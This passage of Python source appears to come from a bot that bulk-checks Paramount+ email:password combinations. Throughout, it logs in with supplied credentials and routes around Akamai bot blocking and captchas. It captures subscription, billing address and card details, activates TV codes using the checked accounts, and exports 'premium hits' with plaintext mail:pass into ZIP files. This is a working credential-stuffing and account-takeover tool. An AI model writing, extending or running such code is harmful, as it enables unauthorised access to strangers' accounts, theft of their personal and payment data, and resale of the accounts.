        # wrong_password on hinted region -> try other region
        # once (account may have moved / tail country stale).
    if last and last["verdict"] == "wrong_password":
        last["detail"] = ("Paramount+ rejected the "
                          "email/password on apps-api route(s) "
                          "%s (real verdict, no captcha)"
                          % "/".join(r["region"]
                                     for r in routes))
        return last
    if last and last["verdict"] in ("network_timeout",
                                    "bot_blocked"):
        # Akamai tarpit/block: web fallback only adds a
        # token-fetch hang and mislabels the verdict.
        return last
    web = _check_web_account(email, password, session=session)
    if web["alive"] or web["verdict"] in STOP_VERDICTS:
        return web
    return last or web


def _check_web_account(email, password, session=None):
    """Web login fallback (recaptcha-masked invalid verdict)."""
    s = session or _session()
    token = _fetch_token(s)
    try:
        resp = _request(s, "post", LOGIN_URL, data={
            "email": email, "password": password,
            "tk_trp": token,
            "recaptchaAction": "FORM_SIGN_IN",
            "recaptchaPartner": "PPLUS"})
    except Exception as exc:
        verdict = "network_timeout" if _is_timeout(exc) else "network"
        return {"alive": False, "verdict": verdict,
                "detail": "Paramount+ sign-in %s — password "
                          "NOT tested" % type(exc).__name__,
                "capture": {"email": email,
                            "email_masked": _mask_email(email)},
                "token": ""}
    body = _json(resp)
    if resp.status_code in (403, 429) or not body:
        verdict, detail = classify_error(
            resp.status_code, resp.text or "")
        return {"alive": False, "verdict": verdict,
                "detail": detail,
                "capture": {"email": email,
                            "email_masked": _mask_email(email)},
                "token": ""}
    if not body.get("success"):
        verdict, detail = classify_error(
            resp.status_code,
            "%s %s" % (body.get("errorCode") or "",
                        body.get("message") or resp.text or ""))
        if verdict == "session_expired":
            verdict = "bot_blocked"
            detail = ("Paramount+ page token could not be "
                      "fetched/accepted — password NOT tested; "
                      "retry once, clean egress if it repeats")
        return {"alive": False, "verdict": verdict,
                "detail": detail,
                "capture": {"email": email,
                            "email_masked": _mask_email(email)},
                "token": ""}
    cap, verdict, detail = _fetch_capture(s, email)
    if cap is None:
        # Login succeeded but capture fetch failed: still alive,
        # capture from login user shape if present.
        user = ((body.get("data") or {}).get("user") or {})
        cap = build_capture(email, {"user": user},
                            "login ok; capture fetch: %s" % verdict)
    cookies = _session_cookies(s)
    return {"alive": True, "verdict": "alive", "detail": "",
            "capture": cap,
            "token": json.dumps(cookies) if cookies else ""}


def check_paramount_cookies(cookies, source_name=""):
    """Cookie-session check (no password)."""
    s = _session(cookies=cookies or {})
    cap, verdict, detail = _fetch_capture(s, None)
    if cap is None:
        return {"alive": False, "verdict": verdict,
                "detail": detail, "capture": {}, "token": ""}
    merged = dict(cookies or {})
    merged.update(_session_cookies(s))
    return {"alive": True, "verdict": "alive", "detail": "",
            "capture": cap, "token": json.dumps(merged)}


def _account_strength(account):
    cap = (account or {}).get("capture") or {}
    score = 0
    if cap.get("is_premium"):
        score += 100
    if cap.get("ad_free"):
        score += 10
    days = cap.get("days_left")
    if isinstance(days, (int, float)):
        score += max(0, min(days, 365)) / 10.0
    return score


def try_paramount_tv_login(code, accounts, session_factory=None):
    """Approve TV code with checked accounts, strongest first.

    Success only on explicit message == "ACTIVATED".
    """
    code = extract_paramount_code(code) or \
        re.sub(r"[\s\-]+", "", str(code or "")).upper()
    accounts = sorted(accounts or [], key=_account_strength,
                      reverse=True)[:MAX_ACCOUNTS_PER_CODE]
    if not accounts:
        return {"ok": False, "verdict": "no_accounts",
                "last_detail": "No Paramount+ account loaded — "
                               "send /paramount and check first.",
                "tried": 0}
    if not code:
        return {"ok": False, "verdict": "invalid_code",
                "last_detail": "No TV code recognised.",
                "tried": 0}
    last_verdict, last_detail, tried = "failed", "", 0
    for acc in accounts:
        tried += 1
        try:
            cookies = json.loads(acc.get("token") or "{}")
            if not isinstance(cookies, dict):
                cookies = {}
        except Exception:
            cookies = {}
        s = (session_factory() if session_factory
             else _session(cookies=cookies))
        token = _fetch_token(s)
        try:
            resp = _request(s, "post", ACTIVATE_URL, data={
                "code": code, "tk_trp": token})
        except Exception as exc:
            last_verdict = ("network_timeout" if _is_timeout(exc)
                            else "network")
            last_detail = "Paramount+ TV activation %s" % \
                type(exc).__name__
            continue
        body = _json(resp)
        message = str(body.get("message") or "")
        if body.get("success") and message.upper() == "ACTIVATED":
            return {"ok": True, "verdict": "activated",
                    "account": acc, "tried": tried,
                    "last_detail": "Paramount+ replied ACTIVATED."}
        if resp.status_code in (403, 429) or not body:
            last_verdict, last_detail = classify_error(
                resp.status_code, resp.text or "")
        elif message.upper() in ("EMPTY", "INVALID",
                                 "INVALID_CODE", "EXPIRED") or \
                "invalid" in message.lower() and \
                "token" not in message.lower():
            last_verdict = "invalid_code"
            last_detail = ("Paramount+ did not recognise that "
                           "TV code (wrong or expired) — get a "
                           "fresh code from the TV.")
            break
        elif "invalid token" in message.lower():
            last_verdict = "session_expired"
            last_detail = ("Paramount+ session expired — check "
                           "the account again with /paramount.")
            continue
        elif "captcha" in message.lower() or \
                "recaptcha" in message.lower():
            last_verdict = "captcha"
            last_detail = "Paramount+ asked for a captcha."
            break
        else:
            last_verdict = "failed"
            last_detail = ("Paramount+ TV activation not "
                           "confirmed (message: %s)"
                           % (message[:80] or resp.status_code))
        if last_verdict in STOP_VERDICTS:
            break
    return {"ok": False, "verdict": last_verdict,
            "last_detail": last_detail, "tried": tried}


# ----------------------------------------------------------------- format
CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"),
    ("Plan ID / package", "plan_id"),
    ("Plan type", "plan_type"), ("Trial", "trial"),
    ("Expired", "is_expired"),
    ("Plan period", "plan_period"),
    ("Status", "subscription_status"),
    ("Premium", "is_premium"), ("Plan active", "plan_active"),
    ("Ad-free (SHOWTIME tier)", "ad_free"),
    ("Expiry", "expiry"),
    ("Next payment date", "next_payment_date"),
    ("Days left", "days_left"), ("Auto-renew", "auto_renew"),
    ("On Hold", "on_hold"),
    ("Cancelled", "cancelled"),
    ("Cancellation date", "cancellation_date"),
    ("Price", "price"), ("Currency", "currency"),
    ("Add-ons", "entitlements"),
    ("Package source", "package_source"),
    ("Vendor", "vendor"),
    ("Payment", "payment_method"),
    ("Payment brand", "payment_brand"),
    ("Payment last4", "payment_last4"),
    ("Payment expiry", "payment_expiry"),
    ("Billed via", "billed_via"),
    ("Name", "name"), ("First name", "first_name"),
    ("Last name", "last_name"), ("Email", "email_masked"),
    ("Country", "country"),
    ("Account status", "account_status"),
    ("Suspended", "suspended"),
    ("Partner subscription", "partner_subscription"),
    ("TV provider (MVPD)", "mvpd"),
    ("Comp user", "comp_user"),
    ("Account ID", "account_id"), ("Region", "region"),
    ("Login route", "login_route"),
    ("Check IP country", "ip_country"),
    ("Session cookies", "session_cookies"),
    ("Status code", "status_code"), ("User type", "user_type"),
    ("User status", "user_status"),
    ("Bundle status", "bundle_status"),
    ("SVOD status", "svod_status"),
    ("Package status", "package_status"),
    ("Vendor user type", "vendor_user_type"),
    ("Packages", "packages"),
    ("Profile type", "profile_type"), ("Opt-in", "opt_in"),
    ("Connections", "connections"),
    ("Registered", "is_registered"), ("Active user", "is_active"),
    ("Ghost", "is_ghost"), ("Third party", "third_party"),
    ("Recurly", "recurly"), ("Reseller", "reseller"),
    ("Unsupported vendor", "unsupported_vendor"),
    ("Region sunset", "region_sunset"),
    ("Edu profile", "edu_profile"),
    ("Scheduled downgrade", "scheduled_downgrade"),
    ("Scheduled price change", "scheduled_price_change"),
    ("Can cancel", "user_can_cancel"),
    ("Billing city", "billing_city"),
    ("Billing state", "billing_state"),
    ("Billing balance", "billing_balance"),
    ("Card expired", "card_expired"),
    ("Billing ID", "billing_id"),
    ("Subscription start", "subscription_start"),
    ("Trial end", "trial_end"),
    ("Profiles count", "profiles_count"),
    ("Profiles", "profiles"),
    ("Devices count", "devices_count"),
    ("Devices", "devices"),
    ("Multi-package tracking", "multi_package_tracking"),
    ("Package status raw", "package_status_raw"),
    ("Package list", "package_list"),
    ("SVOD issues", "svod_issues"),
    ("Recurly package", "recurly_package"),
    ("MVPD authZ", "mvpd_authz"),
    ("MVPD authZ ex-sub", "mvpd_authz_exsub"),
    ("Optimum", "optimum"), ("LC", "is_lc"), ("CF", "is_cf"),
    ("Can edit", "can_edit"),
    ("Native device link", "native_device_link"),
    ("Edu coupon", "edu_coupon"),
    ("Tags package source", "tags_package_source"),
    ("Tags vendor code", "tags_vendor_code"),
    ("MVPD dispute", "mvpd_dispute"),
    ("Downgrade maintenance", "downgrade_maintenance"),
    ("Billing address 1", "billing_address_1"),
    ("Billing address 2", "billing_address_2"),
    ("Billing ZIP", "billing_zip"),
    ("Billing country", "billing_country"),
    ("Currency subunits", "currency_subunits"),
    ("PayPal agreement", "paypal_agreement"),
    ("Recurly instance", "recurly_instance"),
    ("FTC strategy", "ftc_strategy"),
    ("Capture source", "capture_source"),
    ("File tail extra", "tail_extra"),
    ("Live check", "live_check"), ("Checked at", "checked_at"),
]

_FREE_NA_KEYS = {
    "plan_id", "plan_period", "expiry", "next_payment_date",
    "days_left", "auto_renew", "on_hold", "cancelled",
    "cancellation_date", "price", "currency", "entitlements",
    "payment_method", "payment_brand", "payment_last4",
    "payment_expiry", "billed_via"}


def _row_value(cap, key):
    value = (cap or {}).get(key)
    if value is None or value == "":
        if (cap or {}).get("plan") == "Free / no subscription" \
                and key in _FREE_NA_KEYS:
            return None
        return None
    if isinstance(value, bool):
        return "Yes" if value else "No"
    return value


def capture_filled(cap):
    cap = cap or {}
    filled = sum(1 for _l, k in CAPTURE_ROWS
                 if cap.get(k) not in (None, ""))
    return filled, len(CAPTURE_ROWS)


def plain_capture(cap, mailpass=None):
    cap = cap or {}
    lines = []
    if mailpass:
        lines.append("Mail:Pass: %s" % mailpass)
    filled, total = capture_filled(cap)
    lines.append("Capture filled: %d/%d" % (filled, total))
    lines += ["%s: %s" % (label, _row_value(cap, key))
              for label, key in CAPTURE_ROWS
              if _row_value(cap, key) is not None]
    return "\n".join(lines)


_CARD_GROUPS = [
    ("Plan", "crown", "👑", (
        "membership", "plan", "plan_id", "plan_type",
        "trial", "is_expired", "plan_period",
        "subscription_status", "is_premium", "plan_active",
        "ad_free", "expiry", "next_payment_date", "days_left",
        "auto_renew", "on_hold", "cancelled",
        "cancellation_date",
        "price", "currency", "entitlements", "package_source",
        "vendor", "subscription_start", "trial_end",
        "multi_package_tracking", "package_status_raw",
        "package_list", "svod_issues", "recurly_package")),
    ("Payment", "card", "💳", (
        "payment_method", "payment_brand", "payment_last4",
        "payment_expiry", "billed_via", "billing_city",
        "billing_state", "billing_balance", "card_expired",
        "billing_id", "billing_address_1", "billing_address_2",
        "billing_zip", "billing_country", "currency_subunits",
        "paypal_agreement", "recurly_instance",
        "ftc_strategy")),
    ("Account", "user", "👤", (
        "name", "first_name", "last_name", "email_masked",
        "country", "account_status", "suspended",
        "partner_subscription", "mvpd", "comp_user",
        "account_id", "region", "status_code", "user_type",
        "user_status", "bundle_status", "svod_status",
        "package_status", "vendor_user_type", "packages",
        "profile_type", "opt_in", "connections",
        "is_registered", "is_active", "is_ghost",
        "third_party", "recurly", "reseller",
        "unsupported_vendor", "region_sunset", "edu_profile",
        "scheduled_downgrade", "scheduled_price_change",
        "user_can_cancel", "profiles_count", "profiles",
        "devices_count", "devices", "mvpd_authz",
        "mvpd_authz_exsub", "optimum", "is_lc", "is_cf",
        "can_edit", "native_device_link", "edu_coupon",
        "tags_package_source", "tags_vendor_code",
        "mvpd_dispute", "downgrade_maintenance")),
    ("Check", "key", "🔑", ("login_route", "ip_country",
                            "session_cookies", "capture_source",
                            "tail_extra", "live_check",
                            "checked_at")),
]


def format_paramount_card(cap, footer=None):
    cap = cap or {}
    labels = {key: label for label, key in CAPTURE_ROWS}
    sections = []
    for header, slot, fallback, keys in _CARD_GROUPS:
        rows_out = [(labels[k], _row_value(cap, k))

                    for k in keys if k in labels

                    and _row_value(cap, k) is not None]

        if rows_out:

            sections.append({
            "header": header, "slot": slot,
            "fallback": fallback, "rows": rows_out})
    title = "Paramount+ capture"
    if cap.get("plan"):
        title += " — %s" % cap["plan"]
    return uiformat.capture_card(title, sections, footer=footer,
                                 title_slot="success",
                                 title_fallback="🏔")


def format_paramount_failure(verdict, detail):
    msgs = {
        "wrong_password": "Paramount+ rejected the email/password.",
        "bot_blocked": ("Paramount+ bot filter (Akamai) blocked "
                        "the request — password NOT tested. "
                        "Clean egress needed, not a new password."),
        "rate_limited": "Paramount+ rate-limited — wait and retry once.",
        "captcha": ("Paramount+ asked for a captcha — requests "
                    "login cannot pass it; password NOT proven "
                    "wrong."),
        "geo_blocked": ("Paramount+ geo/region restriction from "
                        "this IP — needs egress in the account's "
                        "country."),
        "network_timeout": ("Paramount+ timed out — password NOT "
                            "tested. Retry once."),
        "network": "Network error reaching Paramount+ — password NOT tested.",
        "login_rejected": "Paramount+ rejected the login — not proven wrong password.",
        "session_expired": ("Paramount+ session expired/dead — "
                            "check again with /paramount (fresh "
                            "mail:pass or cookie file)."),
        "invalid_code": "Paramount+ did not recognise that TV code (wrong or expired).",
        "no_accounts": "No Paramount+ account loaded — send /paramount and check first.",
    }
    bullets = [msgs.get(verdict, "Paramount+ check failed.")]
    if detail and detail not in bullets[0]:
        bullets.append(detail)
    return uiformat.capture_card(
        "Paramount+ check failed",
        [{"header": "What happened", "slot": "error",
          "fallback": "❌", "bullets": bullets}],
        title_slot="error", title_fallback="🏔")


def _counts(results):
    alive = [r for r in results if r.get("alive")]
    premium = sum(1 for r in alive
                  if (r.get("capture") or {}).get("is_premium"))
    expired = sum(1 for r in alive
                  if (r.get("capture") or {}).get("is_expired")
                  and not (r.get("capture") or {})
                  .get("is_premium"))
    free = sum(1 for r in alive
               if (r.get("capture") or {}).get("is_premium")
               is False
               and not (r.get("capture") or {})
               .get("is_expired"))
    unknown = len(alive) - premium - expired - free
    base = sc.counts(results)
    base.update({"alive": len(alive),
            "unknown": unknown,
            "failed": len(results) - len(alive)})
    return base


def format_paramount_progress(done, total, hits=0, premium=0,
                              free=0, failed=0, stage="checking",
                              skipped=0, expired=0,
                              elapsed_s=None, last_hits=None,
                              bad=None, errors=None,
                              on_hold=0):
    if bad is None:
        bad = max(0, failed - (errors or 0))
    if errors is None:
        errors = max(0, failed - bad)
    return uiformat.progress_card(
        "Paramount+", done, total, hits=premium, bad=bad,
        free=free, errors=errors, elapsed_s=elapsed_s,
        last_hits=last_hits, on_hold=on_hold,
        expired=expired)

def format_paramount_summary(results, total, meta=None,
                             stopped=None):
    meta = meta or {}
    c = _counts(results)
    bullets = [
        "Checked: %d/%d" % (len(results), total),
        "✅ Hits: %d  (👑 Premium active)" % c["hit"],
        "🆓 Free: %d" % c["free"],
        "⏸ On-Hold: %d" % c["on_hold"],
        "⌛ Expired: %d" % c["expired"],
        "❌ Bad: %d" % c["bad"],
        "🔵 Retrying: %d" % c["retrying"],
    ]
    if meta.get("skipped"):
        bullets.append("Skipped lines: %d" % meta["skipped"])
    if meta.get("duplicates"):
        bullets.append("Duplicates removed: %d"
                       % meta["duplicates"])
    if meta.get("capped"):
        bullets.append("Over the %d cap, not checked: %d"
                       % (meta.get("cap") or BULK_CAP,
                          meta["capped"]))
    if stopped:
        bullets.append(
            "⏸ Stopped early (%s) — %d account(s) not checked. "
            "Partial results below; wait before retrying the "
            "rest." % (stopped, max(0, total - len(results))))
    if c["alive"]:
        bullets.append("Alive accounts saved for /paramounttv "
                       "(strongest first, 12h).")
    if c.get("unknown"):
        bullets.append(
            "❔ %d alive account(s) have no plan data: "
            "Paramount apps-api login exposes no subscription "
            "and web capture does not recognise apps-api "
            "sessions — counted as plan-unknown, NOT free. "
            "Cookie session or a capture-tail file proves "
            "premium/free." % c["unknown"])
    bullets.append("PREMIUM ONLY accepted: results/ZIP contain "
                   "premium accounts only (mail:pass premium "
                   "only); free/unknown/expired/failed counted "
                   "in separate files, never mixed into hits.")
    return uiformat.capture_card(
        "Paramount+ bulk check done",
        [{"header": "Summary", "slot": "success",
          "fallback": "🏔", "bullets": bullets}],
        title_slot="success", title_fallback="🏔")


def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    """Results txt; mail:pass on every hit, never on fails."""
    meta = meta or {}
    c = _counts(results)
    lines = ["Paramount+ check results",
             "Source: %s" % (source_name or "bot input"),
             "Checked: %d/%d  %s"
             % (len(results),
                total if total is not None else len(results),
                sc.classify.summary_line(results))]
    if meta.get("skipped") or meta.get("duplicates") \
            or meta.get("capped"):
        lines.append("Skipped lines: %d  Duplicates: %d  "
                     "Over cap: %d" % (meta.get("skipped", 0),
                                        meta.get("duplicates", 0),
                                        meta.get("capped", 0)))
    if stopped:
        lines.append("Stopped early: %s (partial results)"
                     % stopped)
    lines.append("PREMIUM ACTIVE hits below only; Free / "
                 "On-Hold / Expired in separate files; "
                 "mail:pass premium only.")
    lines.append("")
    premium_results = sc.premium_results(results)
    # Horizontal: ONE pipe line per premium account.
    for r in premium_results:
        lines.append(sc.pipe_line(
            r.get("capture") or {}, CAPTURE_ROWS,
            mailpass=r.get("mailpass")
            if r.get("alive") else None))
    return "\n".join(lines) + "\n"


def build_hits_zip(results, source_name=""):
    alive = sc.premium_results(results)
    if not alive and not (sc.free_results(results)
                          or sc.on_hold_results(results)
                          or sc.expired_results(results)
                            or sc.problem_results(results)):
        return None
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        if alive:
            zf.writestr("hits.txt", render_results_file(
                results, source_name))
        for i, r in enumerate(alive, 1):
            cap = r.get("capture") or {}
            kind = "premium" if cap.get("is_premium") else "free"
            zf.writestr("captures/%03d_%s.txt" % (i, kind),
                        sc.pipe_line(cap, CAPTURE_ROWS, mailpass=r.get("mailpass"))
                        + "\n")
        sc._write_all_category_folders(
            zf, "Paramount+", CAPTURE_ROWS, (), results,
            source_name)
    return buf.getvalue()


def build_premium_zip(results, source_name=""):
    """Premium-only ZIP: premium.txt + captures (mail:pass)."""
    premium = sc.premium_results(results)
    if not premium and not (sc.free_results(results)
                            or sc.on_hold_results(results)
                            or sc.expired_results(results)
                            or sc.problem_results(results)):
        return None
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        if premium:
            zf.writestr("premium.txt", render_results_file(
                results, source_name))
        for i, r in enumerate(premium, 1):
            zf.writestr("captures/%03d_premium.txt" % i,
                        sc.pipe_line(r.get("capture") or {}, CAPTURE_ROWS, mailpass=r.get("mailpass"))
                        + "\n")
        sc._write_all_category_folders(
            zf, "Paramount+", CAPTURE_ROWS, (), results,
            source_name)
    return buf.getvalue()
